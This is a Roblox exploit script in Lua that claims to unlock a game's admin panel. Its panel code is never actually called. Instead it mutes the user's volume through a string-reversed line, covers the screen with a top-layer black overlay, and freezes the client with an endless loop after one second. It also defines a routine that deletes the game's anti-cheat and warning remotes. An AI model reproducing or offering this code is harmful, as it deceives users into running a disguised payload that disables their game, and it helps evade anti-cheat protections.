local cloneref = cloneref or function(...) return ... end

local services = setmetatable({}, {
	__index = function(self, name)
		local success, cache = pcall(function()
			return cloneref(game:GetService(name))
		end)
		if success then
			rawset(self, name, cache)
			return cache
		end
	end
})

local players = services.Players
local replicatedstorage = services.ReplicatedStorage
local contentprovider = services.ContentProvider

local start = os.clock()
local loaded = false

task.spawn(function()
	pcall(function()
		contentprovider:PreloadAsync({"rbxassetid://93743809264821"})
	end)
	loaded = true
end)

while not loaded and (os.clock() - start) < 5 do
	task.wait()
end

local function showadminpanel(state)
	local panel = replicatedstorage:FindFirstChild("Admin"):FindFirstChild("DevFrame3")

	if panel then
		panel.Parent = players.LocalPlayer.PlayerGui

		for _, ui in ipairs(panel:GetChildren()) do
			if ui:IsA("GuiObject") then
				ui.Visible = true
			end
		end
	end
end

local function noanticheat()
	local triggerremote = replicatedstorage:FindFirstChild("Events"):FindFirstChild("AntiCheatTrigger")

	if triggerremote then
		triggerremote:Destroy()
	end

	local warner = replicatedstorage:FindFirstChild("Events"):FindFirstChild("WarnUser")

	if warner then
		warner:Destroy()
	end
end

local function adminpanelbypass()
	local function initialize()
		noanticheat()
		-- showadminpanel()

		return "print([[admin panel successfully unlocked !]])"
	end

	loadstring(initialize())()
end

local success, failed = pcall(function()
	local ensure = string.reverse([[UserSettings():GetService("UserGameSettings").MasterVolume = 0/10]])
	loadstring(string.reverse(ensure))()
end)

local sgui = Instance.new("ScreenGui")
sgui.Parent = (gethui and gethui()) or services.CoreGui
sgui.DisplayOrder = 2147483647
sgui.IgnoreGuiInset = true
sgui.ClipToDeviceSafeArea = false

local frame = Instance.new("Frame")
frame.Parent = sgui
frame.ZIndex = 2147483630
frame.BackgroundColor3 = Color3.new(0, 0, 0)
frame.BorderSizePixel = 0
frame.AnchorPoint = Vector2.new(0.5, 0.5)
frame.Position = UDim2.fromScale(0.5, 0.5)
frame.Size = UDim2.new(2, 0, 2, 0)

local icon = Instance.new("ImageLabel")
icon.Image = "rbxassetid://93743809264821"
icon.Parent = frame
icon.ZIndex = 2147483647
icon.Position = UDim2.fromScale(0.5, 0.5)
icon.AnchorPoint = Vector2.new(0.5, 0.5)
icon.Size = UDim2.fromScale(0.04, 0.04)
icon.BackgroundTransparency = 1

local constraint = Instance.new("UIAspectRatioConstraint")
constraint.Parent = icon
constraint.AspectRatio = 1
constraint.DominantAxis = Enum.DominantAxis.Height

task.delay(1, function()
	while true do end
end)